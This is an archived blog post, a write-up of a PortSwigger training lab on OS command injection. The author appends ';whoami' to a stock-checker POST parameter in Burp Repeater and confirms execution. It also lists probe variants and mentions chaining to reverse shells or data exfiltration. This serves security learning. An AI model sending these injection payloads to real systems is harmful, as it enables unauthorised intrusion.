# I PWNED A STOCK CHECKER USING ;whoami IN A POST REQUEST

- **Source URL:** https://medium.com/@RootPwned/i-pwned-a-stock-checker-using-whoami-in-a-post-request-099a5ad36fe5?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905093837/https://medium.com/@RootPwned/i-pwned-a-stock-checker-using-whoami-in-a-post-request-099a5ad36fe5
- **Fetched:** 2026-12-21
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9967 (id 9967)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 💥 I PWNED A STOCK CHECKER USING `;whoami` IN A POST REQUEST 😈🔥

*This lab is from PortSwigger Web Security Academy — “OS Command Injection, Simple Case”*

## 🧠 TL;DR

I used a sneaky `;whoami` in a **POST request** to pop a shell command 💣 and dump the backend server user like a boss 😤

This wasn't just a URL hack — we got down & dirty with Burp Suite Repeater. Let's break it down ⬇️

## 🛠 Setup

🧩 Lab: PortSwigger Web Security Academy — Command Injection

🔧 Tool: Burp Suite (Community Edition works just fine)

🧠 Goal: Exploit the app to execute `whoami` and read the server's current user

## 🔍 Step 1: Identify the Vulnerable Endpoint

On the frontend, you’ve got a simple **stock checker** form.

But the **request method is POST**, not GET!

We intercept it and find this 👇 in Burp:

```
POST /product/stock HTTP/2
Host: <your-lab>.web-security-academy.net
...
Content-Type: application/x-www-form-urlencoded
productId=4&storeId=2
```
Looks chill? Nope. 😮💨

That `storeId` is about to become our way in 😈

## 💉 Step 2: Inject a Shell Payload

We modify the POST body in Burp’s **Repeater tab**:

`productId=4&storeId=2;whoami`
Here’s why it slaps:

- The server likely runs something like:
- `stock_checker 4 2`
- Our payload makes it:
- `stock_checker 4 2;whoami`
- So it runs **two commands**. That semicolon is the MVP 🏆

## ⚡ Step 3: Send & Read the Response

Hit **Send** in Repeater…

👇 And there it is in the raw response:

```
40
peter-n2cplw
```
That `peter-n2cplw`?

Yeah, that’s the username of the OS running the web app.

**Command injection = confirmed** 💯✅

## 🧠 Why This Works

The backend executes your input *without* sanitization.

It trusts your `storeId` and passes it **directly** into a shell command. That’s a rookie mistake — and that’s how we get in 🧠💻

## ⚠️ Real-World Relevance

Command injection is **critical** severity (CVSS 9.8+).

If we can chain this with something like `curl`, `wget`, or `bash -c`, we could drop reverse shells or exfil data 😳

## 🧪 Pro Tips

- Always test for injection with `;whoami`, `|whoami`, `&&whoami`
- Watch how **responses change**
- Always check request method (GET vs POST matters)
- Use Burp Repeater to tinker fast 🔁

## 🚀 Conclusion: Lab = SOLVED 🔥

Another one for the hacker portfolio 🧠

Command injection might seem rare, but **when it hits, it hits hard** 💣

## 🧠 Follow Me for More Hacks

🧑💻 [YouTube](https://www.youtube.com/@RootPwn) 📸 [Instagram](https://www.instagram.com/rootpwned/)

✍️ [Medium](/@RootPwned) 🐙 [GitHub](https://github.com/sumanth192)

🐦 [Twitter](https://x.com/RootPwned) 💼 [LinkedIn](https://www.linkedin.com/in/rootpwned/)

#CommandInjection #WebSecurity #EthicalHacking #RootPwn #BugBounty #BurpSuite #CTF #InfoSec #RedTeam #OSInjection #GenZHacker #CyberSecurity #Pentest #SecurityResearch #TryHackMe #HackTheBox #HackingTips
